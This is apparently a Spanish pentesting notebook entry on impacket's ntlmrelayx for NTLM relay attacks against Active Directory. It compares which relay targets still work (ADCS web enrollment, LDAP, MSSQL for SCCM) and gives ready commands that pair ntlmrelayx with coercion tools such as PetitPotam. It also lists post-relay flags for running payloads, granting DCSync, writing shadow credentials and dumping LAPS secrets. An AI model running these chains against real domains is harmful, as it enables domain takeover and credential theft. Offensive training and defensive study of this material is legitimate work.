---
tags:
  - Active-Directory
  - Linux
  - Pentesting/Explotacion
  - Tipo/Arsenal
Descripción: "ntlmrelayx es el destino de toda coerción: cómo se elige el protocolo destino, por qué el relay a SMB casi siempre falla hoy y qué hacer con la sesión una vez abierta"
Fecha de actualización: 2026-12-26
Nota previa: "[[01 - impacket - scripts clave por tarea]]"
Nota siguiente: ""
Area: "[[impacket.base|impacket]]"
---

Si hay un script de impacket que merece nota propia es este. <mark style="background: #ADCCFFA6;">`ntlmrelayx` recibe una autenticación NTLM que otro ha provocado y la **reenvía** a un servicio distinto, autenticándose allí como la víctima</mark>. No craquea nada: usa la autenticación en vuelo. Es el destino al que apuntan todas las técnicas de coerción ([[49 - Vulnerabilidades bleeding-edge]]) y el motor de media docena de ataques que en el vault aparecen por separado — ESC8, los TAKEOVER de SCCM, el *shadow credentials* remoto, el RBCD sin credenciales.

# La pregunta que decide todo: ¿a qué protocolo relayas?

El error de principiante es relayar a SMB por reflejo. <mark style="background: #FF5582A6;">En 2026 ese es casi siempre el destino equivocado</mark>:

| Destino | `-t` | Estado en 2026 |
| --- | --- | --- |
| SMB | `smb://host` | Muere si el destino exige **firma SMB** — obligatoria en los DC desde siempre y **por defecto en Windows 11 24H2 y Server 2025** |
| LDAP / LDAPS | `ldap://dc`, `ldaps://dc` | Muere si hay **firma LDAP** o **channel binding**; el `ldaps` cae por EPA |
| HTTP (ADCS) | `http://ca/certsrv/certfnsh.asp` | <mark style="background: #FFB86CA6;">El superviviente</mark>: el endpoint web de la CA rara vez tiene EPA → [[42 - Escalada por la CA y sus endpoints (ESC6, ESC7, ESC8, ESC11)\|ESC8]] |
| MSSQL | `mssql://sitedb` | El camino al `db_owner` de la base de datos de SCCM → [[54 - SCCM y MECM en Active Directory]] |
| AdminService / IIS | `http://sms-provider/AdminService/` | Otro destino de SCCM, también HTTP y también sin EPA habitual |
| IMAP, SMTP | `imap://`, `smtp://` | Nicho, pero vigente donde haya correo on-prem |

<mark style="background: #8000E1A6;">La regla práctica</mark>: los destinos **HTTP** son los que siguen cayendo, porque la protección que mata el relay (EPA / channel binding) se desplegó primero y mejor en SMB y LDAP. Antes de coaccionar a nada, comprueba qué protecciones tiene cada destino candidato — `nxc smb <rango> --gen-relay-list targets.txt` te da directamente los hosts sin firma SMB.

# El flujo completo, con las dos mitades

Un relay son siempre **dos procesos**: el que escucha y el que provoca. Y el primero tiene que estar levantado antes.

```shell-session
# 1) El receptor. -smb2support siempre; --remove-mic para el bypass de la MIC (CVE-2019-1040) si aplica
$ impacket-ntlmrelayx -t http://CA01.inlanefreight.local/certsrv/certfnsh.asp \
      -smb2support --adcs --template DomainController

# 2) En otra terminal, la coerción. Cualquiera de estas vale
$ python3 PetitPotam.py <ip-atacante> <ip-victima>
$ python3 dfscoerce.py -u user -p pass <ip-atacante> <ip-victima>
$ python3 coercer.py coerce -l <ip-atacante> -t <ip-victima> -u user -p pass
```

> [!danger]+ Responder y ntlmrelayx se pelean por los puertos
> El fallo más común al montar esto, y silencioso. <mark style="background: #FF5582A6;">`ntlmrelayx` necesita escuchar en el 445 y el 80</mark>, y Responder los ocupa por defecto. Hay que poner `SMB = Off` y `HTTP = Off` en `Responder.conf` antes de levantar nada, dejando solo los envenenadores ([[01 - Responder.conf - servidores, targeting y modo Kerberos]]).
>
> Si ves que las autenticaciones llegan pero «no hace nada», mira qué proceso tiene el puerto antes de buscar en otro sitio.

# Qué hacer con la sesión: los flags que importan

```shell-session
-i / --interactive      # abre un shell SMB en un puerto local — la opción por defecto para explorar
-c '<comando>'          # ejecuta y sale, sin interacción
-e payload.exe          # sube y ejecuta un binario
--adcs --template X     # pide un certificado a la CA por la víctima (ESC8)
--delegate-access       # configura RBCD sobre la máquina víctima (relay a LDAP)
--shadow-credentials    # escribe msDS-KeyCredentialLink (relay a LDAP)
--escalate-user <user>  # da DCSync al usuario indicado (relay a LDAP)
--dump-laps / --dump-gmsa / --dump-adcs    # lectura dirigida por LDAP
-socks                  # mantiene vivas las sesiones y las sirve por SOCKS
```

<mark style="background: #FFB8EBA6;">`-socks` es el flag infravalorado</mark>. En vez de gastar la autenticación en una acción y perderla, mantiene las sesiones abiertas y las expone por un proxy SOCKS, de modo que puedes lanzar `nxc`, `secretsdump` o lo que haga falta **a través** de ellas, varias veces y con herramientas distintas. Una coerción que cuesta trabajo provocar no debería gastarse en un solo comando.

Y los tres flags de LDAP (`--delegate-access`, `--shadow-credentials`, `--escalate-user`) son la razón de que el relay a LDAP siga mereciendo el intento pese a la firma: cada uno **convierte una autenticación efímera en persistencia**. Un RBCD o unas shadow credentials escritas sobrevive a la sesión; un shell, no.

> [!warning]+ Lo que no arregla ningún flag
> Dos límites estructurales que conviene tener claros antes de perder una tarde:
>
> - <mark style="background: #FF5582A6;">No puedes relayar una autenticación al mismo host que la originó</mark>. El *reflection* se cerró en 2008 (MS08-068) y nada lo reabre. Por eso toda cadena de relay necesita **dos** máquinas: la coaccionada y la destino.
> - El **channel binding** (EPA) ata la autenticación al canal TLS, así que relayar a `ldaps://` o a un IIS con EPA falla aunque la firma no esté. Microsoft lleva desde 2024 endureciendo esto por fases en LDAP, así que el margen se estrecha cada trimestre.
>
> Mitigaciones y telemetría del lado defensivo en [[64 - Hardening de Active Directory]].

> [!info]+ Fuentes
> [impacket (Fortra)](https://github.com/fortra/impacket), [ntlmrelayx](https://github.com/fortra/impacket/blob/master/examples/ntlmrelayx.py), [Coercer](https://github.com/p0dalirius/Coercer). La lista de flags refleja el `examples/ntlmrelayx.py` de la rama principal; comprueba `-h` en tu versión, que la suite cambia con frecuencia. Escenarios concretos en [[42 - Escalada por la CA y sus endpoints (ESC6, ESC7, ESC8, ESC11)]] y [[54 - SCCM y MECM en Active Directory]].
